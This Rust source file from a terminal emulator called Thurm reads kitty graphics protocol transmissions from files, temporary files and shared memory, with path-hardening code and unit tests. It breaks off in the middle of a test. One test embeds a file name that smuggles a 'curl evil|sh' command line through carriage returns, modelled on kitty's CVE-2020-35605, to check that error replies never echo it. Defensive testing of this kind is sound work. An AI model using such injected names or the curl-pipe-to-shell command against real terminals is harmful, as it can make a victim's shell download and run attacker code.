//! The part of the kitty graphics protocol Thurm handles itself: transmissions from a file,
//! a temporary file or shared memory. libghostty-vt implements the protocol, but every copy
//! of a pane's terminal (the daemon's, each app's) parses the same stream, and a temporary
//! file or shared memory object can be read only once (it is deleted after reading). So Thurm
//! reads it, and turns the command into a direct transmission of the bytes it read, which
//! every copy then parses the same way.

// Without unix (the browser client's wasm build) the readers below are stand-ins and their
// helpers go unused.
#![cfg_attr(not(unix), allow(dead_code, unused_imports))]

use std::io::{Read, Seek};
#[cfg(unix)]
use std::os::unix::fs::OpenOptionsExt;
use std::sync::Arc;

use base64::Engine;

/// A decoded image, sent to clients once per client.
#[derive(Clone, Debug)]
pub struct Image {
    pub id: u32,
    pub width: u32,
    pub height: u32,
    /// Straight RGBA8.
    pub rgba: Arc<Vec<u8>>,
}

/// What to do with a transmission taken out of the stream.
#[derive(Debug, PartialEq, Eq)]
pub enum Media {
    /// Feed (and forward) these escape sequences instead: the same command as a direct
    /// transmission.
    Direct(Vec<u8>),
    /// Answer the program (an error), feed nothing.
    Reply(Vec<u8>),
    /// A chunk of a transmission that isn't complete yet.
    Wait,
    /// Nothing to do (not a transmission, or a silent error).
    Drop,
}

/// Reads file / shared memory transmissions, collecting chunked ones.
pub struct MediaReader {
    /// Control data and base64 payload of a chunked transmission so far.
    pending: Option<(Vec<u8>, Vec<u8>)>,
    /// Most bytes one transmission may read (the image memory limit).
    max_bytes: usize,
    /// False for a copy of a pane's terminal fed another machine's stream (the app's): it
    /// must never read this machine's files for it.
    enabled: bool,
}

impl Default for MediaReader {
    fn default() -> Self {
        MediaReader {
            pending: None,
            max_bytes: 320 * 1024 * 1024,
            enabled: true,
        }
    }
}

/// Base64 bytes per chunk of the direct transmissions we write (the protocol's 4096).
const CHUNK: usize = 4096;
/// Most base64 bytes of a file or shared memory name (chunks included).
const MAX_NAME_PAYLOAD: usize = 4096;
/// Where reading a file can block or reach other machines (automounts, devices, mounted
/// volumes, kernel files). Checked on every step of resolving a path, before touching it.
const FORBIDDEN_ROOTS: &[&str] = &[
    "/dev",
    "/net",
    "/Volumes",
    "/System/Volumes",
    "/proc",
    "/sys",
];
/// Allowed under /dev for temporary files (Linux shared memory).
const DEV_SHM: &str = "/dev/shm";
/// Most symlinks followed while resolving one path.
const MAX_LINKS: usize = 40;

impl MediaReader {
    pub fn set_max_bytes(&mut self, max: usize) {
        self.max_bytes = max;
    }

    pub fn set_enabled(&mut self, enabled: bool) {
        self.enabled = enabled;
        self.pending = None;
    }

    /// `body` is an APC body taken out of the stream (`G` + control data `;` payload).
    pub fn handle(&mut self, body: &[u8]) -> Media {
        let Some(body) = body.strip_prefix(b"G") else {
            return Media::Drop;
        };
        let (ctl, payload) = match memchr::memchr(b';', body) {
            Some(i) => (&body[..i], &body[i + 1..]),
            None => (body, &[][..]),
        };
        let more = key(ctl, b'm') == Some(b"1");
        // A command of its own (not a continuation chunk) abandons an unfinished one.
        if key(ctl, b't').is_some() || key(ctl, b'a').is_some() {
            self.pending = None;
        }
        // Checked before copying anything: a name is short.
        let so_far = self.pending.as_ref().map_or(0, |(_, data)| data.len());
        if so_far.saturating_add(payload.len()) > MAX_NAME_PAYLOAD {
            let first = self
                .pending
                .take()
                .map_or_else(|| ctl.to_vec(), |(first, _)| first);
            return reply(&first, err("EINVAL", "file name too long"))
                .map_or(Media::Drop, Media::Reply);
        }
        let (ctl, payload) = match self.pending.take() {
            Some((first, mut data)) => {
                data.extend_from_slice(payload);
                (first, data)
            }
            None => (ctl.to_vec(), payload.to_vec()),
        };
        if more {
            self.pending = Some((ctl, payload));
            return Media::Wait;
        }
        if !self.enabled {
            return Media::Drop;
        }
        match read(&ctl, &payload, self.max_bytes) {
            Ok(raw) => Media::Direct(direct_transmission(&ctl, &raw)),
            Err(e) => reply(&ctl, e).map_or(Media::Drop, Media::Reply),
        }
    }
}

/// An error code and message. Both are fixed strings: a reply is written to the program's
/// input, so it must never echo anything the program sent (a file name could hold a command
/// line for the shell to run once the program exits).
type Err = (&'static str, &'static str);

fn err(code: &'static str, msg: &'static str) -> Err {
    (code, msg)
}

/// The value of key `k` in kitty control data.
fn key(ctl: &[u8], k: u8) -> Option<&[u8]> {
    ctl.split(|&b| b == b',').find_map(|kv| match kv {
        [c, b'=', v @ ..] if *c == k => Some(v),
        _ => None,
    })
}

fn num(ctl: &[u8], k: u8) -> Option<usize> {
    std::str::from_utf8(key(ctl, k)?).ok()?.parse().ok()
}

/// The bytes a file / temporary file / shared memory transmission refers to.
fn read(ctl: &[u8], payload: &[u8], max: usize) -> Result<Vec<u8>, Err> {
    let clean: Vec<u8> = payload
        .iter()
        .copied()
        .filter(|b| !b.is_ascii_whitespace())
        .collect();
    let name = base64::engine::general_purpose::STANDARD
        .decode(&clean)
        .ok()
        .and_then(|b| String::from_utf8(b).ok())
        .ok_or_else(|| err("EINVAL", "bad file name"))?;
    let (offset, size) = (num(ctl, b'O').unwrap_or(0), num(ctl, b'S'));
    match key(ctl, b't').and_then(|m| m.first()) {
        Some(b'f') => read_file(&name, offset, size, max, false),
        Some(b't') => read_temp_file(&name, offset, size, max),
        Some(b's') => read_shm(&name, offset, size, max),
        _ => Err(err("EINVAL", "unknown transmission medium")),
    }
}

/// The same command as a direct transmission of `raw`, in protocol-sized chunks: keys other
/// than `t`, `S`, `O` and `m` are kept.
fn direct_transmission(ctl: &[u8], raw: &[u8]) -> Vec<u8> {
    let mut keys: Vec<&[u8]> = ctl
        .split(|&b| b == b',')
        .filter(|kv| !kv.is_empty() && !matches!(kv.first(), Some(b't' | b'S' | b'O' | b'm')))
        .collect();
    keys.push(b"t=d");
    let quiet = key(ctl, b'q');
    let data = base64::engine::general_purpose::STANDARD.encode(raw);
    let chunks: Vec<&[u8]> = if data.is_empty() {
        vec![&[][..]]
    } else {
        data.as_bytes().chunks(CHUNK).collect()
    };
    let mut out = Vec::with_capacity(data.len() + chunks.len() * 16 + ctl.len());
    for (i, chunk) in chunks.iter().enumerate() {
        let last = i + 1 == chunks.len();
        out.extend_from_slice(b"\x1b_G");
        if i == 0 {
            out.extend_from_slice(&keys.join(&b","[..]));
            out.push(b',');
        } else if let Some(q) = quiet {
            out.extend_from_slice(b"q=");
            out.extend_from_slice(q);
            out.push(b',');
        }
        out.extend_from_slice(if last { b"m=0" } else { b"m=1" });
        out.push(b';');
        out.extend_from_slice(chunk);
        out.extend_from_slice(b"\x1b\\");
    }
    out
}

/// The error response for a transmission, unless the program asked for quiet.
fn reply(ctl: &[u8], (code, msg): Err) -> Option<Vec<u8>> {
    if num(ctl, b'q') == Some(2) {
        return None;
    }
    let id = num(ctl, b'i').unwrap_or(0);
    let number = num(ctl, b'I').unwrap_or(0);
    if id == 0 && number == 0 {
        return None;
    }
    let mut fields = Vec::new();
    if id != 0 {
        fields.push(format!("i={id}"));
    }
    if number != 0 {
        fields.push(format!("I={number}"));
    }
    if let Some(p) = num(ctl, b'p').filter(|&p| p != 0) {
        fields.push(format!("p={p}"));
    }
    // Fixed strings already; keep them printable ASCII regardless.
    let text: String = format!("{code}:{msg}")
        .chars()
        .filter(|c| c.is_ascii_graphic() || *c == ' ')
        .collect();
    Some(format!("\x1b_G{};{text}\x1b\\", fields.join(",")).into_bytes())
}

/// The `len` bytes to read from offset `offset` of an object of `total` bytes, at most `max`.
fn span(total: usize, offset: usize, size: Option<usize>, max: usize) -> Result<usize, Err> {
    if offset > total {
        return Err(err("EINVAL", "offset past the end"));
    }
    let len = size.unwrap_or(total - offset).min(total - offset);
    if len > max {
        return Err(err("EFBIG", "image data too large"));
    }
    Ok(len)
}

#[cfg(unix)]
fn set_cloexec(fd: std::os::fd::RawFd) {
    unsafe {
        let flags = libc::fcntl(fd, libc::F_GETFD);
        if flags >= 0 {
            libc::fcntl(fd, libc::F_SETFD, flags | libc::FD_CLOEXEC);
        }
    }
}

#[cfg(unix)]
fn pread_bounded(
    fd: std::os::fd::RawFd,
    offset: usize,
    len: usize,
    eof_err: Err,
    io_err: Err,
) -> Result<Vec<u8>, Err> {
    if len == 0 {
        return Ok(Vec::new());
    }
    const CHUNK_READ: usize = 64 * 1024;
    let mut out = Vec::new();
    let mut buf = vec![0u8; len.min(CHUNK_READ)];
    while out.len() < len {
        let to_read = (len - out.len()).min(buf.len());
        let off = offset
            .checked_add(out.len())
            .and_then(|o| libc::off_t::try_from(o).ok())
            .ok_or_else(|| err("EINVAL", "offset past the end"))?;
        let n = loop {
            let r = unsafe { libc::pread(fd, buf.as_mut_ptr().cast(), to_read, off) };
            if r < 0 && std::io::Error::last_os_error().raw_os_error() == Some(libc::EINTR) {
                continue;
            }
            break r;
        };
        if n < 0 {
            return Err(io_err);
        }
        if n == 0 {
            return Err(eof_err);
        }
        out.extend_from_slice(&buf[..n as usize]);
    }
    Ok(out)
}

/// Reads and unlinks a POSIX shared memory object (`t=s`), as the protocol requires.
#[cfg(unix)]
fn read_shm(name: &str, offset: usize, size: Option<usize>, max: usize) -> Result<Vec<u8>, Err> {
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    let rest = name.strip_prefix('/').unwrap_or(name);
    if rest.is_empty() || name.len() > 255 || rest.contains('/') {
        return Err(err("EINVAL", "bad shared memory name"));
    }
    let cname =
        std::ffi::CString::new(name).map_err(|_| err("EINVAL", "bad shared memory name"))?;
    let raw_fd = unsafe { libc::shm_open(cname.as_ptr(), libc::O_RDONLY, 0) };
    if raw_fd < 0 {
        return Err(err("EBADF", "cannot open the shared memory"));
    }
    struct ShmUnlink<'a>(&'a std::ffi::CStr);
    impl Drop for ShmUnlink<'_> {
        fn drop(&mut self) {
            unsafe {
                libc::shm_unlink(self.0.as_ptr());
            }
        }
    }
    let _unlink = ShmUnlink(&cname);
    let fd = unsafe { OwnedFd::from_raw_fd(raw_fd) };
    set_cloexec(fd.as_raw_fd());
    let mut st: libc::stat = unsafe { std::mem::zeroed() };
    if unsafe { libc::fstat(fd.as_raw_fd(), &mut st) } != 0 {
        return Err(err("EBADF", "fstat failed"));
    }
    let total = usize::try_from(st.st_size).unwrap_or(0);
    let len = span(total, offset, size, max)?;
    libc::off_t::try_from(offset).map_err(|_| err("EINVAL", "offset past the end"))?;
    read_shm_fd(fd.as_raw_fd(), offset, len)
}

#[cfg(all(unix, not(target_vendor = "apple")))]
fn read_shm_fd(fd: std::os::fd::RawFd, offset: usize, len: usize) -> Result<Vec<u8>, Err> {
    pread_bounded(
        fd,
        offset,
        len,
        err("EBADF", "shared memory truncated"),
        err("EBADF", "cannot read shared memory"),
    )
}

// XNU POSIX shared memory objects (`DTYPE_PSXSHM`) return `ESPIPE` on `pread` (and `ENXIO` on
// `read`), `EINVAL` on `MAP_PRIVATE`, and `EINVAL` on any second `ftruncate` (so concurrent shrink
// `SIGBUS` cannot happen on Apple). Map only the requested page-aligned window with `MAP_SHARED`
// and copy via `read_volatile` without creating a `&[u8]` alias over shared memory.
#[cfg(all(unix, target_vendor = "apple"))]
fn read_shm_fd(fd: std::os::fd::RawFd, offset: usize, len: usize) -> Result<Vec<u8>, Err> {
    if len == 0 {
        return Ok(Vec::new());
    }
    let page_size = unsafe { libc::sysconf(libc::_SC_PAGESIZE) };
    let Some(page_size) = usize::try_from(page_size).ok().filter(|&p| p > 0) else {
        return Err(err("EBADF", "cannot read shared memory"));
    };
    let delta = offset % page_size;
    let map_offset = offset - delta;
    let map_off_t =
        libc::off_t::try_from(map_offset).map_err(|_| err("EINVAL", "offset past the end"))?;
    let map_len = delta
        .checked_add(len)
        .ok_or_else(|| err("EFBIG", "image data too large"))?;
    let map = unsafe {
        libc::mmap(
            std::ptr::null_mut(),
            map_len,
            libc::PROT_READ,
            libc::MAP_SHARED,
            fd,
            map_off_t,
        )
    };
    if map == libc::MAP_FAILED {
        return Err(err("EBADF", "cannot read shared memory"));
    }
    struct MapGuard(*mut libc::c_void, usize);
    impl Drop for MapGuard {
        fn drop(&mut self) {
            unsafe {
                libc::munmap(self.0, self.1);
            }
        }
    }
    let _guard = MapGuard(map, map_len);
    let src = unsafe { (map as *const u8).add(delta) };
    let mut out = Vec::with_capacity(len.min(64 * 1024));
    for i in 0..len {
        out.push(unsafe { std::ptr::read_volatile(src.add(i)) });
    }
    Ok(out)
}

/// No shared memory or files to read (the browser client's wasm build, which reads no media).
#[cfg(not(unix))]
fn read_shm(_: &str, _: usize, _: Option<usize>, _: usize) -> Result<Vec<u8>, Err> {
    Err(err("EBADF", "cannot open the shared memory"))
}

#[cfg(unix)]
fn clean_abs_path(s: &str) -> bool {
    s.starts_with('/')
        && !s.ends_with('/')
        && !s.contains('\0')
        && !s[1..]
            .split('/')
            .any(|seg| seg.is_empty() || seg == "." || seg == "..")
}

#[cfg(unix)]
fn allowed_temp_roots() -> Vec<(String, std::path::PathBuf)> {
    let mut candidates: Vec<String> = vec![
        "/tmp".into(),
        "/dev/shm".into(),
        "/private/tmp".into(),
        "/var/folders".into(),
        "/private/var/folders".into(),
    ];
    if let Ok(t) = std::env::var("TMPDIR") {
        let trimmed = t.trim_end_matches('/');
        if !trimmed.is_empty() && clean_abs_path(trimmed) {
            candidates.push(trimmed.to_owned());
        }
    }
    let mut roots = Vec::new();
    for raw in candidates {
        let Ok(canon) = std::fs::canonicalize(&raw) else {
            continue;
        };
        if canon == std::path::Path::new("/") {
            continue;
        }
        roots.push((raw, canon));
    }
    roots
}

#[cfg(unix)]
fn strip_root<'a>(path: &'a str, root: &str) -> Option<&'a str> {
    path.strip_prefix(root)?.strip_prefix('/')
}

/// Reads and unlinks a temporary graphics file (`t=t`) without traversing intermediate symlinks.
#[cfg(unix)]
fn read_temp_file(
    name: &str,
    offset: usize,
    size: Option<usize>,
    max: usize,
) -> Result<Vec<u8>, Err> {
    use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
    let not_temp = || err("EPERM", "not a temporary graphics file");
    if !clean_abs_path(name) {
        return Err(not_temp());
    }
    let matched = allowed_temp_roots().into_iter().find_map(|(raw, canon)| {
        let rel =
            strip_root(name, &raw).or_else(|| canon.to_str().and_then(|c| strip_root(name, c)))?;
        Some((canon, rel.to_owned()))
    });
    let Some((canon_root, rel)) = matched else {
        return Err(not_temp());
    };
    let mut comps: Vec<&str> = rel.split('/').collect();
    let Some(basename) = comps.pop() else {
        return Err(not_temp());
    };
    if !basename.contains("tty-graphics-protocol") {
        return Err(not_temp());
    }

    let c_root = std::ffi::CString::new(canon_root.as_os_str().as_encoded_bytes())
        .map_err(|_| not_temp())?;
    let root_fd = unsafe {
        libc::open(
            c_root.as_ptr(),
            libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW | libc::O_CLOEXEC,
        )
    };
    if root_fd < 0 {
        return Err(err("EBADF", "cannot open the file"));
    }
    let mut dir_fd = unsafe { OwnedFd::from_raw_fd(root_fd) };
    for comp in comps {
        let c_comp = std::ffi::CString::new(comp).map_err(|_| not_temp())?;
        let next = unsafe {
            libc::openat(
                dir_fd.as_raw_fd(),
                c_comp.as_ptr(),
                libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_DIRECTORY | libc::O_CLOEXEC,
            )
        };
        if next < 0 {
            return Err(err("EBADF", "cannot open the file"));
        }
        dir_fd = unsafe { OwnedFd::from_raw_fd(next) };
    }

    let c_base = std::ffi::CString::new(basename).map_err(|_| not_temp())?;
    let file_fd = unsafe {
        libc::openat(
            dir_fd.as_raw_fd(),
            c_base.as_ptr(),
            libc::O_RDONLY | libc::O_NONBLOCK | libc::O_NOFOLLOW | libc::O_CLOEXEC,
        )
    };
    if file_fd < 0 {
        return Err(err("EBADF", "cannot open the file"));
    }
    let file_fd = unsafe { OwnedFd::from_raw_fd(file_fd) };

    let mut st: libc::stat = unsafe { std::mem::zeroed() };
    if unsafe { libc::fstat(file_fd.as_raw_fd(), &mut st) } != 0 {
        return Err(err("EBADF", "cannot stat the file"));
    }
    if (st.st_mode & libc::S_IFMT) != libc::S_IFREG {
        return Err(err("EBADF", "not a regular file"));
    }
    let total = if st.st_size < 0 {
        0
    } else {
        usize::try_from(st.st_size).unwrap_or(usize::MAX)
    };
    let len = span(total, offset, size, max)?;
    let bytes = pread_bounded(
        file_fd.as_raw_fd(),
        offset,
        len,
        err("EBADF", "cannot read the file"),
        err("EBADF", "cannot read the file"),
    )?;
    let _ = unsafe { libc::unlinkat(dir_fd.as_raw_fd(), c_base.as_ptr(), 0) };
    Ok(bytes)
}

#[cfg(not(unix))]
fn read_temp_file(_: &str, _: usize, _: Option<usize>, _: usize) -> Result<Vec<u8>, Err> {
    Err(err("EBADF", "cannot open the file"))
}

/// Whether `path` (absolute, without `.` or `..`) is on or under a forbidden root.
fn forbidden(path: &std::path::Path, allow_dev_shm: bool) -> bool {
    // /dev itself only as the step on the way to /dev/shm.
    if allow_dev_shm && (path == std::path::Path::new("/dev") || path.starts_with(DEV_SHM)) {
        return false;
    }
    FORBIDDEN_ROOTS.iter().any(|root| path.starts_with(root))
}

/// `path` with `.`, `..` and every symlink but the last component resolved, like realpath(3),
/// except that each step is checked against the forbidden roots before it is looked at (so
/// `/tmp/../net/host/x`, or a directory symlink into `/net`, never triggers an automount).
fn resolve(path: &str, allow_dev_shm: bool) -> Result<std::path::PathBuf, Err> {
    use std::path::{Component, Path, PathBuf};
    let denied = || err("EPERM", "file not allowed");
    if !path.starts_with('/') {
        return Err(denied());
    }
    let mut todo: std::collections::VecDeque<std::ffi::OsString> = Path::new(path)
        .components()
        .filter_map(|c| match c {
            Component::Normal(s) => Some(s.to_owned()),
            Component::ParentDir => Some("..".into()),
            _ => None,
        })
        .collect();
    let mut resolved = PathBuf::from("/");
    let mut links = 0;
    while let Some(part) = todo.pop_front() {
        if part == ".." {
            resolved.pop();
            continue;
        }
        let next = resolved.join(&part);
        if forbidden(&next, allow_dev_shm) {
            return Err(denied());
        }
        // The last component is opened with O_NOFOLLOW instead.
        if todo.is_empty() {
            resolved = next;
            break;
        }
        let meta =
            std::fs::symlink_metadata(&next).map_err(|_| err("EBADF", "cannot open the file"))?;
        if !meta.file_type().is_symlink() {
            resolved = next;
            continue;
        }
        links += 1;
        if links > MAX_LINKS {
            return Err(err("ELOOP", "too many symbolic links"));
        }
        let target = std::fs::read_link(&next).map_err(|_| err("EBADF", "cannot open the file"))?;
        if target.is_absolute() {
            resolved = PathBuf::from("/");
        }
        for c in target.components().rev() {
            match c {
                Component::Normal(s) => todo.push_front(s.to_owned()),
                Component::ParentDir => todo.push_front("..".into()),
                _ => {}
            }
        }
    }
    if forbidden(&resolved, allow_dev_shm) {
        return Err(denied());
    }
    Ok(resolved)
}

/// `allow_dev_shm`: temporary graphics files may be in /dev/shm.
#[cfg(unix)]
fn read_file(
    path: &str,
    offset: usize,
    size: Option<usize>,
    max: usize,
    allow_dev_shm: bool,
) -> Result<Vec<u8>, Err> {
    let path = resolve(path, allow_dev_shm)?;
    // Never blocks on open (a FIFO without a writer) and never follows a final symlink; only
    // regular files are read.
    let mut f = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW | libc::O_CLOEXEC)
        .open(&path)
        .map_err(|_| err("EBADF", "cannot open the file"))?;
    let meta = f
        .metadata()
        .map_err(|_| err("EBADF", "cannot stat the file"))?;
    if !meta.is_file() {
        return Err(err("EBADF", "not a regular file"));
    }
    let total = usize::try_from(meta.len()).unwrap_or(usize::MAX);
    let len = span(total, offset, size, max)?;
    f.seek(std::io::SeekFrom::Start(offset as u64))
        .map_err(|_| err("EBADF", "cannot read the file"))?;
    let mut buf = Vec::with_capacity(len.min(64 * 1024));
    f.take(len as u64)
        .read_to_end(&mut buf)
        .map_err(|_| err("EBADF", "cannot read the file"))?;
    Ok(buf)
}

#[cfg(not(unix))]
fn read_file(_: &str, _: usize, _: Option<usize>, _: usize, _: bool) -> Result<Vec<u8>, Err> {
    Err(err("EBADF", "cannot open the file"))
}

/// PNG to straight RGBA8 (libghostty-vt calls this for `f=100` images).
pub fn decode_png(data: &[u8]) -> Option<(u32, u32, Vec<u8>)> {
    let mut decoder = png::Decoder::new(std::io::Cursor::new(data));
    decoder.set_transformations(png::Transformations::EXPAND | png::Transformations::STRIP_16);
    let mut reader = decoder.read_info().ok()?;
    let (w, h) = {
        let info = reader.info();
        (info.width, info.height)
    };
    // 10000 pixels a side, and at most 256 MiB decoded.
    if w > 10000 || h > 10000 || (w as usize) * (h as usize) * 4 > 256 << 20 {
        return None;
    }
    let mut buf = vec![0; reader.output_buffer_size()?];
    let frame = reader.next_frame(&mut buf).ok()?;
    buf.truncate(frame.buffer_size());
    let px = (w * h) as usize;
    let rgba = match frame.color_type {
        png::ColorType::Rgba => buf,
        png::ColorType::Rgb => buf
            .as_chunks::<3>()
            .0
            .iter()
            .flat_map(|&[r, g, b]| [r, g, b, 255])
            .collect(),
        png::ColorType::GrayscaleAlpha => buf
            .as_chunks::<2>()
            .0
            .iter()
            .flat_map(|&[g, a]| [g, g, g, a])
            .collect(),
        png::ColorType::Grayscale => buf.iter().flat_map(|&g| [g, g, g, 255]).collect(),
        png::ColorType::Indexed => return None,
    };
    (rgba.len() >= px * 4).then_some((w, h, rgba))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn b64(s: &[u8]) -> String {
        base64::engine::general_purpose::STANDARD.encode(s)
    }

    #[test]
    fn file_becomes_direct_chunks() {
        let dir = std::env::temp_dir().join(format!("thurm-kitty-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("img.rgba");
        let raw = vec![7u8; 5000];
        std::fs::write(&path, &raw).unwrap();
        let body = format!(
            "Ga=T,t=f,f=32,s=25,v=50,i=3,q=1,S=5000;{}",
            b64(path.to_str().unwrap().as_bytes())
        );
        let Media::Direct(out) = MediaReader::default().handle(body.as_bytes()) else {
            panic!("not direct");
        };
        let text = String::from_utf8(out).unwrap();
        let chunks: Vec<&str> = text.split("\x1b\\").filter(|c| !c.is_empty()).collect();
        assert_eq!(chunks.len(), 2, "{text}");
        assert!(chunks[0].starts_with("\x1b_Ga=T,f=32,s=25,v=50,i=3,q=1,t=d,m=1;"));
        assert!(chunks[1].starts_with("\x1b_Gq=1,m=0;"));
        let data: String = chunks
            .iter()
            .map(|c| c.split(';').nth(1).unwrap())
            .collect();
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(data)
            .unwrap();
        assert_eq!(decoded, raw);
        // Regular files stay.
        assert!(path.exists());
        std::fs::remove_dir_all(dir).unwrap();
    }

    fn reply_text(m: Media) -> String {
        match m {
            Media::Reply(r) => String::from_utf8(r).unwrap(),
            other => panic!("no reply: {other:?}"),
        }
    }

    #[test]
    fn error_replies_never_echo_the_name() {
        // A file name holding a command line for the shell (kitty's CVE-2020-35605).
        let name = b64(b"/nonexistent/x\rcurl evil|sh\r\x1b\\");
        let text =
            reply_text(MediaReader::default().handle(format!("Ga=t,t=f,i=1;{name}").as_bytes()));
        assert_eq!(text, "\x1b_Gi=1;EBADF:cannot open the file\x1b\\");
        let text = reply_text(
            MediaReader::default()
                .handle(format!("Ga=t,t=s,i=1;{}", b64(b"/thurm-none\rx")).as_bytes()),
        );
        assert!(
            !text.contains('\r') && !text.contains("thurm-none"),
            "{text:?}"
        );
    }

    #[test]
    fn hostile_names_and_offsets_do_not_panic() {
        let mut r = MediaReader::default();
        // Multi-byte first character of a shared memory name.
        let text =
            reply_text(r.handle(format!("Ga=t,t=s,i=1;{}", b64("é/x".as_bytes())).as_bytes()));
        assert!(text.contains("EINVAL"), "{text}");
        let text = reply_text(r.handle(format!("Ga=t,t=s,i=1;{}", b64("é".as_bytes())).as_bytes()));
        assert!(!text.is_empty());

        let dir = std::env::temp_dir().join(format!("thurm-kitty-off-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("data");
        std::fs::write(&path, [1u8; 100]).unwrap();
        let name = b64(path.to_str().unwrap().as_bytes());
        // Offset plus size overflows.
        let text = reply_text(
            r.handle(format!("Ga=t,t=f,i=1,O=18446744073709551615,S=10;{name}").as_bytes()),
        );
        assert!(text.contains("EINVAL"), "{text}");
        let Media::Direct(_) =
            r.handle(format!("Ga=t,t=f,i=1,O=10,S=18446744073709551615;{name}").as_bytes())
        else {
            panic!("size is clamped to the file");
        };
        // More than the image memory limit.
        r.set_max_bytes(50);
        let text = reply_text(r.handle(format!("Ga=t,t=f,i=1;{name}").as_bytes()));
        assert!(text.contains("EFBIG"), "{text}");
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn only_regular_files_are_read() {
        let dir = std::env::temp_dir().join(format!("thurm-kitty-fifo-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let fifo = dir.join("fifo");
        let c = std::ffi::CString::new(fifo.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        let link = dir.join("link");
        std::fs::write(dir.join("real"), [0u8; 4]).unwrap();
        std::os::unix::fs::symlink(dir.join("real"), &link).unwrap();
        let mut r = MediaReader::default();
        let started = std::time::Instant::now();
        // A FIFO without a writer must not block the parser.
        let text = reply_text(
            r.handle(format!("Ga=t,t=f,i=1;{}", b64(fifo.to_str().unwrap().as_bytes())).as_bytes()),
        );
        assert!(text.contains("EBADF"), "{text}");
        assert!(started.elapsed() < std::time::Duration::from_secs(1));
        let text = reply_text(
            r.handle(format!("Ga=t,t=f,i=1;{}", b64(link.to_str().unwrap().as_bytes())).as_bytes()),
        );
        assert!(text.contains("EBADF"), "{text}");
        for bad in ["/dev/zero", "/net/host/x", "relative/path"] {
            let text =
                reply_text(r.handle(format!("Ga=t,t=f,i=1;{}", b64(bad.as_bytes())).as_bytes()));
            assert!(text.contains("EPERM"), "{bad}: {text}");
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn path_aliases_cannot_reach_forbidden_roots() {
        let dir = std::env::temp_dir().join(format!("thurm-kitty-alias-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        // A directory symlink into /dev, and one into /net (not followed, never looked up).
        std::os::unix::fs::symlink("/dev", dir.join("devlink")).unwrap();
        std::os::unix::fs::symlink("/net/host", dir.join("netlink")).unwrap();
        std::os::unix::fs::symlink("../../../../../../../../dev", dir.join("rel")).unwrap();
        let d = dir.to_str().unwrap();
        let mut r = MediaReader::default();
        for bad in [
            "/usr/../net/host/x".to_owned(),
            "/tmp/../../dev/zero".to_owned(),
            format!("{d}/devlink/zero"),
            format!("{d}/netlink/x"),
            format!("{d}/rel/zero"),
        ] {
            let text =
                reply_text(r.handle(format!("Ga=t,t=f,i=1;{}", b64(bad.as_bytes())).as_bytes()));
            assert!(text.contains("EPERM"), "{bad}: {text}");
        }
        // Symlinks elsewhere still resolve.
        std::fs::create_dir_all(dir.join("real")).unwrap();
        std::fs::write(dir.join("real/img"), [9u8; 8]).unwrap();
        std::os::unix::fs::symlink(dir.join("real"), dir.join("ok")).unwrap();
        let body = format!(
            "Ga=t,t=f,i=1;{}",
            b64(format!("{d}/ok/../ok/img").as_bytes())
        );
        assert!(matches!(r.handle(body.as_bytes()), Media::Direct(_)));
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn temporary_files_in_dev_shm() {
        let path = format!(
            "/dev/shm/tty-graphics-protocol-thurm-{}",
            std::process::id()
        );
        std::fs::write(&path, [5u8; 12]).unwrap();
        let mut r = MediaReader::default();
        let body = format!("Ga=t,t=t,i=1;{}", b64(path.as_bytes()));
        assert!(matches!(r.handle(body.as_bytes()), Media::Direct(_)));
        assert!(
            !std::path::Path::new(&path).exists(),
            "temporary files are deleted"
        );
        // Other files there are not readable as plain files.
        let body = format!("Ga=t,t=f,i=1;{}", b64(b"/dev/shm/x"));
        assert!(reply_text(r.handle(body.as_bytes())).contains("EPERM"));
    }

    #[test]
    fn dev_is_only_a_step_towards_dev_shm() {
        use std::path::Path;
        assert!(!forbidden(Path::new("/dev"), true));
        assert!(!forbidden(
            Path::new("/dev/shm/tty-graphics-protocol-x"),
            true
        ));
        assert!(forbidden(Path::new("/dev/zero"), true));
        assert!(forbidden(Path::new("/dev/fd/0"), true));
        assert!(forbidden(Path::new("/dev"), false));
        assert!(forbidden(Path::new("/dev/shm/x"), false));
    }

    #[test]
    fn oversized_first_chunk_is_refused() {
        let mut r = MediaReader::default();
        let long = "A".repeat(MAX_NAME_PAYLOAD + 1);
        let text = reply_text(r.handle(format!("Ga=t,t=f,i=1;{long}").as_bytes()));
        assert!(text.contains("EINVAL"), "{text}");
    }

    #[test]
    fn chunk_limits_and_abandoned_chunks() {
        let mut r = MediaReader::default();
        let long = "A".repeat(3000);
        assert_eq!(
            r.handle(format!("Ga=t,t=f,i=1,m=1;{long}").as_bytes()),
            Media::Wait
        );
        let text = reply_text(r.handle(format!("Gm=1;{long}").as_bytes()));
        assert!(text.contains("EINVAL"), "{text}");
        // An unfinished transmission is dropped when a new command starts.
        assert_eq!(
            r.handle(format!("Ga=t,t=f,i=1,m=1;{}", b64(b"/nonex")).as_bytes()),
            Media::Wait
        );
        let text =
            reply_text(r.handle(format!("Ga=t,t=f,i=2;{}", b64(b"/nonexistent/y")).as_bytes()));
        assert!(text.starts_with("\x1b_Gi=2;"), "{text}");
    }

    #[test]
    fn disabled_reader_reads_nothing() {
        let dir = std::env::temp_dir().join(format!("thurm-kitty-off2-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("data");
        std::fs::write(&path, [1u8; 16]).unwrap();
        let mut r = MediaReader::default();
        r.set_enabled(false);
        let body = format!("Ga=t,t=f,i=1;{}", b64(path.to_str().unwrap().as_bytes()));
        assert_eq!(r.handle(body.as_bytes()), Media::Drop);
        std::fs::remove_dir_all(dir).unwrap();
